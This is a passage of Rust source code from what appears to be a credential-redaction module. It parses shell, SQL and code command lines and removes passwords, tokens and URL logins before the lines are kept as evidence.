            self.text(Text { s: &line[from..to], at: &at[from..to] }, language, if from == 0 { 0 } else { DEPTH }, Command::default());
            from = to;
        }
    }

    /// The secrets of a text of its own, `depth` quotes deep. `now`: what is known of the command it starts with. What
    /// is known of its last one comes back.
    fn text(&mut self, t: Text, language: Language, depth: usize, now: Command) -> Command {
        let tokens = read(t, language, depth >= DEPTH);
        let was = (self.now, self.language);
        (self.now, self.language) = (now, language);
        self.walk(t, &tokens, depth, false);
        self.language = was.1;
        std::mem::replace(&mut self.now, was.0)
    }

    /// The words of a text one by one. `args`: they are a program's arguments, not a line.
    fn walk(&mut self, t: Text, tokens: &[Token], depth: usize, args: bool) {
        let word = |i: usize| tokens.get(i).and_then(|x| x.word(t));
        // the commands around the brackets it is in; the word before; whether a command starts, and whether the
        // name of a file comes, behind < or >
        let (mut around, mut before, mut first, mut file) = (Vec::new(), "", !args, false);
        // the first word alone is what the shell gets that is one more on the way
        let mut given = std::mem::take(&mut self.now.role);
        // up to where a value was looked for in vain that goes on to the end of its command
        let (mut i, mut tried) = (0, 0);
        // what a word has in $( ) within its quotes is run by the shell that reads this
        for c in tokens.iter().filter_map(|x| if let Token::Word(.., Some(q)) = x { Some(&q.commands) } else { None }).flatten() {
            self.text(Text { s: &c.s, at: &c.at }, self.language, depth + 1, Command::default());
        }
        while let Some(it) = tokens.get(i) {
            i += 1;
            let Some(w) = word(i - 1) else {
                before = "";
                match it {
                    Token::Command(q) => {
                        let language = if matches!(self.language, Language::Bash | Language::Fish) { self.language } else { Language::Shell };
                        let its = self.text(Text { s: &q.s, at: &q.at }, language, depth + 1, Command::default());
                        // `which mysql` -pPASSWORD
                        if first {
                            self.now = its;
                        }
                        first = false;
                    }
                    Token::End(b'(' | b'$') => {
                        around.push((self.now, first));
                        (self.now, first) = (Command::default(), true);
                    }
                    Token::End(b')') => {
                        let was = around.pop();
                        first = was.is_none();
                        if let Some((now, false)) = was {
                            self.now = now;
                        }
                    }
                    Token::End(b'&') | Token::Redirect => {}
                    _ => (self.now.account, first) = (false, true),
                }
                self.now.next = Next::Plain;
                file = matches!(it, Token::Redirect);
                continue;
            };
            if std::mem::take(&mut file) {
                // (it announces nothing: in `<<<--password id` it is id that runs)
                self.argument(&w, "", args, false, depth);
                self.now.next = Next::Plain;
                continue;
            }
            let after = word(i).filter(|_| !args);
            let next = std::mem::take(&mut self.now.next);
            // (a list with another program: [["useradd", "bob"], ["mkdir", "-p", "/x"]]; ["-p", "x"] goes on with the one before)
            if self.language == Language::Code && w.within(0) == 0 && w.s.starts_with('[') && !w.s.trim_start_matches('[').starts_with('-') {
                (self.now.options, self.now.role) = (0, Role::Other);
            }
            // password=str("x"), 'password' => bcrypt('x')
            if self.language == Language::Code && matches!(tokens.get(i), Some(Token::End(b'('))) && word(i + 1).is_some_and(|v| quoted(&v)) && {
                let (name, call) = w.s.split_at(w.s.rfind(['=', '>', ':']).map_or(0, |i| i + 1));
                let (name, call) = if name.ends_with("::") || name.is_empty() && call.starts_with('\\') { split_class(w.s) } else { (name, call) };
                wraps(call) && if name.is_empty() { matches!(next, Next::Secret | Next::Listed) } else { secret_name(name.trim_end_matches(['=', '>', ':']).trim_start_matches(['$', '@', ':', '[', '{'])) }
            } {
                around.push((self.now, false));
                self.now = Command { next: Next::Secret, ..Default::default() };
                (i, first, before) = (i + 1, false, "");
                continue;
            }
            // ('password' => bcrypt('x'): that is a function, and not the password)
            if let Some(gets) = matches!(next, Next::Secret | Next::Listed).then(|| self.called(t, tokens, i, w.s, matches!(next, Next::Listed))).flatten() {
                if gets {
                    around.push((self.now, false));
                    self.now = Command { next: Next::Secret, ..Default::default() };
                    i += 1;
                }
                (first, before) = (false, "");
                continue;
            }
            if self.value(&w, next, args || w.within(0) == 0, depth) {
                (before, first) = ("", false);
                continue;
            }
            if first && !SQL.iter().any(|s| w.s.eq_ignore_ascii_case(s)) {
                self.now = Command { account: self.now.account, ..Default::default() };
            }
            // what is handed to a program that reads a password: echo x | sudo -S id
            if first && !self.doubt && matches!(w.s, "echo" | "printf") && let Some(end) = fed(t, tokens, i) {
                if let (Some(a), Some(b)) = (word(i), word(end - 1)) {
                    self.cuts.push((a.from, b.to, LEFT_OUT));
                }
                (i, first) = (end, false);
                continue;
            }
            // (PASSWORD('x') in SQL)
            if matches!(tokens.get(i), Some(Token::End(b'('))) && self.language != Language::Code && w.s.rsplit('=').next().is_some_and(|n| n.eq_ignore_ascii_case("password")) && word(i + 1).is_some_and(|v| quoted(&v)) {
                around.push((self.now, false));
                self.now = Command { next: Next::Secret, ..Default::default() };
                (i, first, before) = (i + 1, false, "");
                continue;
            }
            // "password" : "x", ['password' => 'x'
            let key = w.part((0..w.s.len()).find(|i| w.within(*i) != 0 || !matches!(w.s.as_bytes()[*i], b'[' | b'{')).unwrap_or(0), w.s.len());
            if let Some(a) = after && key.is_one(0) && a.within(0) == 0 && let Some(n) = joins(a.s) && (secret_name(key.s) || is_authorization(key.s)) {
                i += 1;
                if a.s.len() == n || self.called(t, tokens, i, &a.s[n..], true).is_some() {
                    self.now.next = Next::Listed;
                    // (=>bcrypt('x') in one word: the function is what comes next)
                    if a.s.len() > n && self.called(t, tokens, i, &a.s[n..], true) == Some(true) {
                        around.push((Command { next: Next::Plain, ..self.now }, false));
                        self.now = Command { next: Next::Secret, ..Default::default() };
                        i += 1;
                    } else if a.s.len() > n {
                        self.now.next = Next::Plain;
                    }
                } else {
                    self.value(&a.part(n, a.s.len()), Next::Listed, false, depth);
                }
                (before, first) = ("", false);
                continue;
            }
            // password = x y, a line of a configuration file: there the value goes on to the end
            let name = w.s.trim_start_matches(['$', '@', ':']);
            if let Some(a) = after && i > tried && !self.doubt && w.within.is_empty() && plain_name(name) && !name.starts_with('-') && a.within(0) == 0 && a.s.starts_with('=') && let Some(n) = joins(a.s) && secret_name(name) {
                // (the value can be glued to the =)
                let (at, from) = if a.s.len() > n { (i, n) } else { (i + 1, 0) };
                // (a list or an object has names of its own)
                let lists = |v: &Word| v.within(from) == 0 && v.s[from..].starts_with(['{', '[']) && (v.within(from + 1) != 0 || v.s[from + 1..].starts_with(['"', '\'']));
                if self.language == Language::Code && from == 0 && word(at).is_some_and(|f| wraps(f.s) || self.called(t, tokens, at + 1, f.s, false).is_some()) {
                    self.now.next = Next::Secret;
                    (i, before, first) = (at, "", false);
                    continue;
                }
                let value = word(at).filter(|v| !lists(v));
                if let Some(v) = value.filter(|v| quoted(&v.part(from, v.s.len())) || self.language == Language::Code && prefix(v, from) > 0) {
                    let (to, rest) = v.value_in_list(from, &|i| v.within(i) == 0);
                    self.hide(&v, from, to, depth);
                    self.scan(&v, rest, word(at + 1).is_some(), depth);
                    (i, before, first) = (at + 1, "", false);
                    continue;
                }
                let end = at + tokens[at..].iter().take_while(|x| matches!(x, Token::Word(..))).count();
                if let Some(v) = value && name.len() == w.s.len() && self.language != Language::Code && let Some(last) = word(end - 1) && !matches!(tokens.get(end), Some(Token::Command(_) | Token::End(b'$'))) && !is_empty(&v.s[from..]) && !(at..end).filter_map(word).any(|x| does(x.s) || self.read_again() && splits_commands(x.s)) {
                    let to = last.inner(if end - 1 == at { from } else { 0 }, last.s.len(), &|i| last.within(i) == 0);
                    self.cuts.push((v.part(from, v.s.len()).from, last.part(0, to).to, LEFT_OUT));
                    (i, before, first) = (end, "", false);
                    continue;
                }
                tried = end;
            }
            let role = std::mem::take(&mut given);
            if role != Role::Other {
                self.now.role = role;
            }
            self.word(&w, before, args, after, depth);
            if role != Role::Other {
                self.now.role = Role::of(base(w.s));
            }
            if self.now.role == Role::Sets && !args && base(w.s) == "env" && !starts_program(tokens[i..].iter().map_while(|x| x.word(t)).take(50)) {
                self.now.role = Role::Prints;
            }
            before = w.s;
            // after a variable comes the program, or another variable: neither is what it announces, but where a list
            // goes on, as in data={"password": "x"}
            let name = &w.s[..token(w.s)];
            if name.ends_with('=') && !args && !name.starts_with('-') && w.within(name.len() - 1) == 0 && plain_name(&name[..name.len() - 1]) {
                if self.now.next != Next::Listed || !after.is_some_and(|a| a.s.ends_with([',', '}', ']']) && a.within(a.s.len() - 1) == 0) {
                    self.now.next = Next::Plain;
                }
                // (sudo's COMMAND=/usr/bin/mysql, a unit's ExecStart=-/usr/bin/curl: that is the program itself)
                if first && ["command", "exec"].iter().any(|k| name.to_ascii_lowercase().contains(k)) && w.s[name.len()..].contains('/') && split(w.s).is_none() {
                    self.program(w.s[name.len()..].trim_start_matches(['-', '@', '+', '!', ':']));
                    first = self.now.options == 0 && self.now.role == Role::Other;
                } else if self.language == Language::Code && w.s[name.len()..].starts_with('[') {
                    first = false; // (a list's first word was the program)
                }
            } else {
                // ({ starts one behind the brackets of a function too; anywhere else it is a word like others)
                let named = || i > 1 && (word(i - 2).is_some_and(|b| matches!(b.s, "time" | "coproc")) || i > 2 && word(i - 3).is_some_and(|b| b.s == "function"));
                let function = w.s == "{" && (i > 1 && matches!(tokens[i - 2], Token::End(b')')) || self.language != Language::Code && named());
                first = !args && w.within(0) == 0 && (function || first && matches!(w.s, "{" | "!" | "do" | "then" | "else" | "elif" | "if" | "while" | "until"));
            }
        }
    }

    /// Whether the word that ends in front of token `i` names a function that is called there, `name`; and then whether
    /// it is one that gets the password itself, as a string. `listed`: a key announced it. Only what is known to be
    /// code has functions everywhere: `\"password\": Ab3(x9` in a text is a password.
    fn called(&self, t: Text, tokens: &[Token], i: usize, name: &str, listed: bool) -> Option<bool> {
        let Some(Token::Word(from, to, ..)) = tokens.get(i.wrapping_sub(1)) else { return None };
        if !matches!(tokens.get(i), Some(Token::End(b'('))) || t.s.as_bytes().get(*to) != Some(&b'(') || t.s[*from..*to].contains(['\'', '"']) || !plain_call(name) {
            return None;
        }
        let gets = wraps(name);
        let inside = t.s[to + 1..].trim_start();
        // (in a text such a bracket is closed again, and nothing is glued to that: Ab3($x9 is a password)
        let closed = || {
            let mut depth = 1;
            let end = t.s[to + 1..].bytes().take(4 << 10).position(|b| {
                depth += i32::from(b == b'(') - i32::from(b == b')');
                depth == 0
            });
            end.is_some_and(|i| t.s[to + i + 2..].chars().next().is_none_or(|c| c.is_whitespace() || ",;]}).-".contains(c)))
        };
        let code = self.language == Language::Code || listed && (gets || inside.starts_with([')', '\'', '"', '$', '\\']) && closed());
        code.then(|| gets && tokens.get(i + 1).and_then(|x| x.word(t)).is_some_and(|v| quoted(&v)))
    }

    /// Leave out a word, or a part of one, that was announced as `next`; false when it is something else. `asks`:
    /// one that starts with a - is an option, and the program asks for the password.
    fn value(&mut self, w: &Word, next: Next, asks: bool, depth: usize) -> bool {
        let to = w.s.len();
        match next {
            Next::Plain => return false,
            Next::Secret | Next::Login(_) if asks && w.s.starts_with('-') => return false,
            // (IDENTIFIED BY PASSWORD 'x')
            Next::Secret if self.now.account && w.s.eq_ignore_ascii_case("password") => return false,
            Next::Secret => {
                // (in a list the comma behind it isn't part of it)
                let own = w.s.trim_end_matches([',', ']']).len();
                let item = own < to && w.within(0) != 0 && w.part(0, own).is_one(0) && w.within(own) == 0;
                let end = if item { w.value_in_list(0, &|i| w.within(i) == 0).0 } else { to };
                self.hide(w, 0, end, depth);
            }
            Next::Login(by) => match w.s.find(by) {
                Some(i) => self.hide(w, i + by.len_utf8(), to, depth),
                None => return false,
            },
            Next::Header(from) if is_scheme(w.s) => self.now.next = Next::Header(from.or(Some(w.from))),
            Next::Header(from) => self.hide(&Word { from: from.unwrap_or(w.from), ..*w }, 0, to, depth),
            Next::Listed if w.within(0) == 0 && w.s.starts_with(['{', '[']) => return false,
            Next::Listed => {
                let (end, after) = w.value_in_list(0, &|i| w.within(i) == 0);
                self.hide(w, 0, end, depth);
                self.scan(w, after, false, depth);
            }
        }
        true
    }

    /// Leave out what stands in the word from here to there. Not a command, or what has the answer of one in it, and
    /// nothing in code that is no string: then the secrets in it are left out.
    fn hide(&mut self, w: &Word, mut from: usize, mut to: usize, depth: usize) {
        to = w.inner(from, to, &|i| w.within(i) == 0);
        let mut works_out = false;
        if self.language == Language::Code && from < to {
            // (password => "x", b"x")
            from += usize::from(w.within(from) == 0 && w.s[from..].starts_with('>') && from + 1 < to);
            let n = prefix(w, from);
            // (f"{run()}" is no string until that has run)
            // (nor is PHP's "{$x->run()}")
            let has = |x: &str| w.s[from..to].contains(x);
            works_out = has("(") && (w.s[from..from + n].contains(['f', 'F']) && has("{") || has("{$"));
            from += n;
        }
        let quote = w.within(from);
        let starts = quote != 0 && (from == 0 || w.within(from - 1) != quote);
        // where its first quotes end
        let one = (from..to).find(|i| w.within(*i) != quote).unwrap_or(to);
        if self.language == Language::Code {
            to = one;
        }
        if self.doubt {
            to = split(&w.s[from..to]).map_or(to, |n| from + n);
        }
        let v = &w.s[from..to];
        if is_empty(v) || quote == 0 && v.starts_with(['<', '>']) {
            return;
        }
        if to == w.s.len() && w.open || does(v) || works_out || self.language == Language::Code && (quote == 0 || if starts { like_code(v) } else { splits_commands(v) }) {
            return self.nested(&w.part(from, to), "", depth, Next::Plain);
        }
        // (ssh and the like split it once more)
        if self.read_again() && (splits_commands(v) || self.now.role == Role::Prints && v.contains('\\')) {
            return self.nested(&w.part(from, to), "", depth, Next::Secret);
        }
        let part = w.part(from, to);
        if quote == 0 || starts {
            self.cuts.push((part.from, part.to, LEFT_OUT));
        } else {
            // it starts within quotes that began before it: they are closed as they were
            self.cuts.push((part.from, w.at[one - 1].1, LEFT_OUT));
            if one < to {
                self.cuts.push((w.quotes[quote as usize - 1].1, part.to, ""));
            }
        }
    }

    /// One word. `after`: the next one of the line.
    fn word(&mut self, w: &Word, before: &str, args: bool, after: Option<Word>, depth: usize) {
        let is = |x: &str| w.s.eq_ignore_ascii_case(x);
        if self.now.role == Role::Shell && w.s.starts_with('-') && !w.s.starts_with("--") && w.s.contains('c') {
            self.now.role = Role::ShellWithC;
        } else if split(w.s).is_none() {
            self.program(w.s);
            // args=["sshpass", "-p", "x"], and the next list of "bob"],["mkdir", "-p", "/x"]
            if self.language == Language::Code && let Some((i, _)) = w.s.rmatch_indices('[').find(|(i, _)| *i > 0 && w.within(*i) == 0) {
                if w.s[..i].ends_with(',') && !w.s[i + 1..].starts_with('-') {
                    (self.now.options, self.now.role) = (0, Role::Other);
                }
                if w.s[..i].ends_with([',', '=']) {
                    self.program(&w.s[i + 1..]);
                }
            }
        }
        if is("identified") || (is("user") || is("role")) && ["create", "alter"].iter().any(|x| before.eq_ignore_ascii_case(x)) || is("password") && before.eq_ignore_ascii_case("set") {
            self.now.account = true;
        } else if is("requirepass") || is("masterauth") || self.now.account && (is("by") || is("password") && after.as_ref().is_some_and(quoted)) {
            self.now.next = Next::Secret;
        }
        self.argument(w, before, args, after.is_some(), depth);
    }

    /// The secrets in an argument of a program. `before`: the word before it. `more`: another one follows in the line.
    fn argument(&mut self, w: &Word, before: &str, args: bool, more: bool, depth: usize) {
        // an option by itself in a list: ["sshpass", "-p", "x"]
        let own = w.s.trim_end_matches([',', ']']).len();
        if own > 0 && own < w.s.len() && w.within(own - 1) != 0 && (own..w.s.len()).all(|i| w.within(i) == 0) && w.part(0, own).is_one(0) && w.s.starts_with('-') && !w.s[..own].contains('=') {
            return self.argument(&w.part(0, own), before, args, more, depth);
        }
        let len = w.s.len();
        let its = SECRET_OPTIONS.iter().enumerate().find(|(i, (_, o, _))| self.now.options & 1 << i != 0 && w.s.strip_prefix(o).is_some_and(|v| !o.starts_with("--") || v.is_empty() || v.starts_with('=')));
        if let Some((i, (_, o, takes))) = its {
            let from = o.len() + usize::from(w.s[o.len()..].starts_with('='));
            // (another -p can be the port of what sshpass starts; curl takes a login for each address)
            if !matches!(takes, Takes::Login(_)) {
                self.now.options &= !(1 << i);
            }
            if from == len {
                self.now.next = match takes {
                    Takes::Glued => Next::Plain,
                    Takes::Secret => Next::Secret,
                    Takes::Login(c) => Next::Login(*c),
                };
                return;
            }
            match takes {
                Takes::Login(c) if !w.s[from..].contains(*c) => {}
                Takes::Login(c) => return self.hide(w, w.s[from..].find(*c).map_or(len, |i| from + i + 1), len, depth),
                _ => return self.hide(w, from, len, depth),
            }
        }
        // one whose name says so, with the secret as the next word
        if w.s.starts_with('-') && (w.s.starts_with("--") || len > "-pass".len()) && !w.s.ends_with('=') && token(w.s) == len && secret_name(w.s) {
            self.now.next = Next::Secret;
            return;
        }
        // (curl -H"X-Api-Key: x")
        if w.s.starts_with('-') && w.within(0) == 0 && w.within(2) != 0 && w.within(1) == 0 {
            return self.argument(&w.part(2, len), &w.s[..2], args, more, depth);
        }
        // whether a shell or an interpreter gets it
        let mut run = match self.now.role {
            _ if self.read_again() => true,
            Role::SetsWithE if matches!(before, "-e" | "--env" | "-c") => false,
            _ => before.starts_with('-') && runs(before),
        };
        // NAME=value, after --env= too; and from where on that shell or interpreter gets it
        let (mut p, mut before, option, mut text) = (0, before, before, 0);
        while let Some(name) = w.s[p..][..token(&w.s[p..])].strip_suffix('=') {
            if name.contains("://") {
                break; // (the login in an address comes first)
            }
            let v = p + name.len() + 1;
            if name.is_empty() && self.now.account || holds_secret(name, w, v) {
                if v == len {
                    if name.is_empty() {
                        self.now.next = Next::Secret; // SET PASSWORD FOR x = 'y'
                    }
                    return;
                }
                // quotes around the value hold it together, unless a shell gets it. Those around the name as well
                // can hold a command that starts by setting a variable
                if run && split(&w.s[v..]).is_some() || w.within(v - 1) != 0 && (run || !self.kept(name, before, &w.s[p..], args)) {
                    return if run { self.nested(&w.part(text, len), option, depth, Next::Plain) } else { self.nested(&w.part(p, len), before, depth, Next::Plain) };
                }
                let (to, rest) = if w.within(v - 1) != 0 || name.starts_with('-') || !name.bytes().any(|b| b.is_ascii_lowercase()) { (len, len) } else { w.value_in_list(v, &|i| w.within(i) == 0) };
                self.hide(w, v, to, depth);
                return self.scan(w, rest, more, depth);
            }
            if runs(name) || p == 0 && name.starts_with('-') {
                (run, text) = (runs(name), v);
            }
            (p, before) = (v, name);
        }
        let c = &w.s[p..];
        // a header, a setting or openssl's pass:x, up to the end of the quotes around it
        let header = matches!(before, "-H" | "--header" | "--proxy-header");
        let name = |c: &str| if header { c.find(':').map(|n| n + 1).filter(|n| named(&c[..*n]).is_some()) } else { named(&c[..token(c)]).or(c.starts_with("pass:").then_some("pass:".len())) };
        if (w.within(p) != 0 || header) && !run && let Some(n) = name(c) && n < c.len() && self.kept(&c[..n - 1], before, c, args) {
            let v = p + n + c[n..].len() - c[n..].trim_start().len();
            return self.hide(w, v, len, depth);
        }
        if run && split(c).is_some() {
            self.nested(&w.part(text, len), option, depth, Next::Plain)
        } else if w.is_one(p) && (split(c).is_some() || self.language(before) == Language::Code) {
            self.nested(&w.part(p, len), before, depth, Next::Plain)
        } else {
            self.scan(w, p, more, depth)
        }
    }

    /// Whether an argument in quotes that starts with this name of a secret is its value to the end, and no command
    /// that begins by setting a variable. `before`: what announced it, an option or another name with a =.
    fn kept(&self, name: &str, before: &str, all: &str, args: bool) -> bool {
        // what is known not to be run: a variable for env or a container, a header, an argument by itself
        let known = self.now.role == Role::Sets || matches!(before, "-H" | "-e" | "-c" | "Environment") || before.starts_with("--") || before.starts_with("-pass") || args && name.starts_with('-');
        known || (args || before.starts_with('-') || name.starts_with('-')) && plain_name(name) && !splits_commands(all)
    }

    /// Whether a shell gets to read what the program was given.
    fn read_again(&self) -> bool {
        matches!(self.now.role, Role::Runs | Role::Prints | Role::ShellWithC)
    }

    /// What the program reads in its argument behind this option.
    fn language(&self, before: &str) -> Language {
        match self.now.role {
            Role::Code if before.starts_with('-') && (runs(before) || matches!(before, "-p" | "-R" | "--print" | "--run")) => Language::Code,
            Role::Sql if matches!(before, "-e" | "--execute") => Language::Sql,
            _ => Language::Shell,
        }
    }

    /// A word whose quotes hold a text of its own: a command for a shell, a statement, JSON.
    fn nested(&mut self, w: &Word, before: &str, depth: usize, next: Next) {
        if depth >= DEPTH {
            return;
        }
        let (mut q, was) = (Quoted::default(), self.doubt);
        let mut t = Text { s: w.s, at: w.at };
        if self.now.role == Role::Prints && t.s.contains('\\') {
            q.unescaped(t, 0, t.s.len(), 0, |c| if c == b'\\' { Some("\n") } else { printed(c) });
            // (printf takes the backslash in front of a quote away, echo doesn't, and who reads it may again)
            self.doubt = true;
            t = Text { s: &q.s, at: &q.at };
        }
        // (ssh h sh -c 'x': what is in the quotes is still an argument, which one more shell gets)
        let role = if matches!(self.now.role, Role::Runs | Role::Prints) && before.starts_with('-') && runs(before) { Role::Runs } else { Role::Other };
        self.text(t, self.language(before), depth + 1, Command { next, role, ..Default::default() });
        self.doubt = was;
    }

    /// The secrets within a word, from `p` on: in an address, in a list such as user=u,password=x, in JSON.
    fn scan(&mut self, w: &Word, mut p: usize, more: bool, depth: usize) {
        let (from, len, one) = (p, w.s.len(), w.is_one(p));
        let own = |i: usize| one || w.within(i) == 0;
        // where that ends which it is in: what stands outside of quotes, the token, and the part of an address,
        // with the last @ in it
        let (mut out, mut stop, mut login) = (0, 0, (0, None));
        while p < len {
            let mut n = 0;
            if own(p) {
                if p >= out {
                    out = (p..len).find(|i| !own(*i)).unwrap_or(len);
                }
                if p >= stop {
                    stop = p + token(&w.s[p..out]);
                }
                n = stop - p;
                let t = &w.s[p..stop];
                if n == 0 {
                    let c = w.s[p..].chars().next().unwrap_or(' ');
                    if matches!(c, '{' | '[') {
                        self.now.next = Next::Plain;
                    }
                    p += c.len_utf8();
                    continue;
                }
                let colon = t.bytes().any(|b| b == b':');
                if colon && let Some((a, b)) = userinfo(w.s, p, t, &mut login) {
                    self.cuts.push((w.at[a].0, w.at[b - 1].1, "(credentials removed)"));
                    p = b;
                    continue;
                }
                let name = t.strip_suffix('=').filter(|n| holds_secret(n, w, p + t.len()));
                let field = if colon { named(t) } else { None };
                let v = p + field.unwrap_or(n);
                if name.is_some() || field.is_some() && v < len {
                    if field.is_some_and(|n| is_authorization(&t[..n - 1])) && more && is_scheme(&w.s[v..]) {
                        self.now.next = Next::Header(Some(w.at[v].0));
                        return;
                    }
                    let (to, rest) = w.value_in_list(v, &own);
                    self.hide(w, v, to, depth);
                    p = rest;
                    continue;
                }
                if let Some(n) = field {
                    if more && w.within(p) == 0 {
                        self.now.next = if is_authorization(&t[..n - 1]) { Next::Header(None) } else { Next::Secret };
                    }
                    return;
                }
                // openssl's -passin
                if t.starts_with("pass:") && p + "pass:".len() < len {
                    return self.hide(w, p + "pass:".len(), len, depth);
                }
                if t.ends_with(['=', ':']) || p + n == len || own(p + n) {
                    p += n;
                    continue;
                }
            } else {
                // "name": "value"
                let q = w.within(p);
                let e = (p..len).find(|i| w.within(*i) != q).unwrap_or(len);
                if e < len && own(e) && let Some(n) = joins(&w.s[e..]) && (secret_name(&w.s[p..e]) || is_authorization(&w.s[p..e])) {
                    let v = e + n;
                    if v == len {
                        self.now.next = if more { Next::Listed } else { Next::Plain };
                        return;
                    }
                    if own(v) && matches!(w.s.as_bytes()[v], b'{' | b'[') {
                        p = v;
                        continue;
                    }
                    let (to, rest) = w.value_in_list(v, &own);
                    self.hide(w, v, to, depth);
                    p = rest;
                    continue;
                }
            }
            // quotes with something glued to them: together they are an argument, or a text of their own
            let e = (p + n.max(1)..len).find(|i| own(*i) && b",:=?{}[]".contains(&w.s.as_bytes()[*i])).unwrap_or(len);
            if p == from && e == len {
                return self.nested(&w.part(p, len), "", depth, Next::Plain);
            }
            let part = w.part(p, e);
            let next = std::mem::take(&mut self.now.next);
            // (a part has parts of its own, which end up here again)
            if depth < DEPTH && !self.value(&part, next, true, depth + 1) {
                self.word(&part, "", false, None, depth + 1);
            }
            p = e;
        }
    }

    /// The program this word names, if it is one that matters here.
    fn program(&mut self, w: &str) {
        let name = base(w);
        // (/var/lib/mysql is its data)
        if w != name && ["/var/", "/etc/", "/srv/", "/run/"].iter().any(|d| w.starts_with(d)) {
            return;
        }
        let its = SECRET_OPTIONS.iter().enumerate().filter(|(_, (p, ..))| p.strip_suffix('*').map_or(name == *p, |p| name.starts_with(p))).fold(0, |all, (i, _)| all | 1 << i);
        if its != 0 || AFTER_SSHPASS.contains(&name) {
            self.now.options = its;
        }
        // (what ssh gets goes to a shell first, whatever that starts)
        if !self.read_again() {
            match Role::of(name) {
                Role::Other if self.now.role == Role::Sets && !w.starts_with('-') && !w.contains('=') => self.now.role = Role::Other,
                Role::Other => {}
                r => self.now.role = r,
            }
        }
    }
}

/// Whether a program comes behind the variables that env is given: without one it prints them.
fn starts_program<'a>(words: impl Iterator<Item = Word<'a>>) -> bool {
    words.skip_while(|w| !w.s.contains('=')).any(|w| !w.s.contains('='))
}

/// Whether the word starts with quotes, or with one that has no second one.
fn quoted(w: &Word) -> bool {
    w.within(0) != 0 || w.quotes.iter().any(|q| q.0 == w.from) || w.s.starts_with(['\'', '"', '\\'])
}

/// Whether nothing is left of a value without its quotes and the brackets that open something.
fn is_empty(value: &str) -> bool {
    value.trim_matches(['\'', '"', '\\', ' ', '{', '[']).is_empty()
}

/// [`split`], and not only at blanks: another command can follow.
fn splits_commands(s: &str) -> bool {
    s.bytes().any(|b| matches!(b, b'\n' | b';' | b'|' | b'&' | b'(' | b')' | b'<' | b'>' | b'`' | 0xef))
}

/// How long the name of a header or a setting that holds a secret is, with the : behind it. `t`: a [`token`].
fn named(t: &str) -> Option<usize> {
    if let Some(h) = t.get(.."authorization:".len()).filter(|h| h.eq_ignore_ascii_case("authorization:")) {
        return Some(h.len());
    }
    let name = &t[..t.find(':')?];
    (name.len() + 1 == t.len() && (is_authorization(name) || plain_name(name) && secret_name(name))).then_some(t.len())
}

/// Where the command that `tokens[i..]` goes on with ends, if all it prints is a password for the one behind the pipe.
fn fed(t: Text, tokens: &[Token], i: usize) -> Option<usize> {
    let words = |from: usize| tokens[from..].iter().map_while(|x| x.word(t));
    let (mut end, mut quiet) = (i, true);
    for w in words(i) {
        let written = (0..w.s.len()).any(|i| matches!(w.s.as_bytes()[i], b'<' | b'>') && w.within(i) == 0);
        (end, quiet) = (end + 1, quiet && !w.open && !does(w.s) && !written);
    }
    let to: Vec<&str> = if end > i && quiet && matches!(tokens.get(end), Some(Token::End(b'|'))) { words(end + 1).map(|w| w.s).collect() } else { return None };
    reads_password(&to).then_some(end)
}

/// Whether a command reads a password from the pipe in front of it: chpasswd, passwd --stdin, and what sudo -S
/// starts, unless that reads on: `echo x | sudo -S sh` runs x where sudo asks for no password.
fn reads_password(words: &[&str]) -> bool {
    let is = |w: &&str, names: &[&str]| names.contains(&base(w));
    let code = takes_code(words) || words.iter().any(|w| is(w, &SHELLS));
    if !code && words.iter().any(|w| is(w, &["chpasswd"]) || matches!(*w, "--stdin" | "--password-stdin")) {
        return true;
    }
    let Some(mut i) = words.iter().position(|w| is(w, &["sudo"])).map(|i| i + 1) else { return false };
    // sudo's own options: those that take a value, -s and -i for a shell
    let valued = STARTERS.iter().find(|(n, _)| *n == "sudo").map_or("", |(_, o)| o);
    let mut asks = false;
    while let Some(o) = words.get(i).and_then(|w| w.strip_prefix('-')) {
        let long = o.starts_with('-');
        let end = if long { 0 } else { o.find(|c| valued.contains(c)).unwrap_or(o.len()) };
        if o[..end].contains(['s', 'i']) || matches!(o, "-shell" | "-login") {
            return false;
        }
        asks |= o[..end].contains('S') || o == "-stdin";
        i += 1 + usize::from(!long && end + 1 == o.len());
    }
    let its = words.get(i..).unwrap_or_default();
    let command = its.iter().any(|w| runs(w) && w.ends_with('c') && !w.starts_with("--"));
    let reads = |(i, w): (usize, &&str)| {
        let args = || its[i + 1..].iter().filter(|a| !a.starts_with('-') || **a == "-");
        match base(w) {
            "xargs" | "tee" | "ssh" | "patch" | "at" | "batch" => true,
            "su" | "runuser" => !command,
            "cat" | "crontab" => args().all(|a| *a == "-"),
            "dd" => !args().take(9).any(|a| a.starts_with("if=")),
            n if SHELLS.contains(&n) => !command && args().next().is_none(),
            n if STARTERS.iter().any(|(s, _)| *s == n) => false,
            _ => takes_code(&its[i..its.len().min(i + 2)]),
        }
    };
    // (of nohup, env and the like it is one of the words behind them)
    let first = its.iter().position(|w| !w.starts_with('-') && !w.contains('='));
    let starter = first.is_some_and(|i| STARTERS.iter().any(|(n, _)| *n == base(its[i])));
    asks && !its.iter().enumerate().skip(first.unwrap_or(0)).take(if starter { its.len() } else { 1 }).any(reads)
}

/// Where the account and its password stand in the address that starts at `p` with the token `t`: from where, and
/// where the @ behind them is. Proxies are written without a scheme too. (nginx:1.27@sha256:... is an image,
/// sftp:bob@host has no password, and git@ in ssh://git@host is no secret, where https://TOKEN@host is one.)
/// `part`: up to where the parts of the address were looked at, and the last @ there.
fn userinfo(s: &str, p: usize, t: &str, part: &mut (usize, Option<usize>)) -> Option<(usize, usize)> {
    let from = t.find("://").map(|i| i + 3);
    if from.is_none() && (t.ends_with('=') || !t.contains(':')) {
        return None;
    }
    let start = p + from.unwrap_or(0);
    if start >= part.0 {
        let end = s[start..].find(|c: char| c.is_whitespace() || "/?#\"'<>".contains(c)).map_or(s.len(), |i| start + i);
        *part = (end.max(start + 1), s[start..end].rfind('@').map(|i| start + i));
    }
    let at = part.1.filter(|a| *a >= start)?;
    let user = &s[start..at];
    let (name, password) = user.split_once(':').unwrap_or((user, ""));
    let is = match from {
        Some(_) => !password.is_empty() || !name.is_empty() && t.contains("http"),
        None => !password.is_empty() && !name.is_empty() && !name.contains('@') && !["mailto", "sip", "sftp"].iter().any(|n| name.ends_with(n)) && !s[at..].starts_with("@sha256:"),
    };
    is.then_some((start, at))
}

/// A process's arguments with the passwords and tokens in them left out, where an option, a name or
/// the program says that is what they are. Command lines are evidence, so the rest stays as it ran.
fn without_secrets(args: &[String]) -> Vec<String> {
    // (no argument has a NUL in it)
    let line = args.join("\0");
    let at: Vec<(u32, u32)> = (0..line.len() as u32).map(|i| (i, i + 1)).collect();
    let mut from = 0;
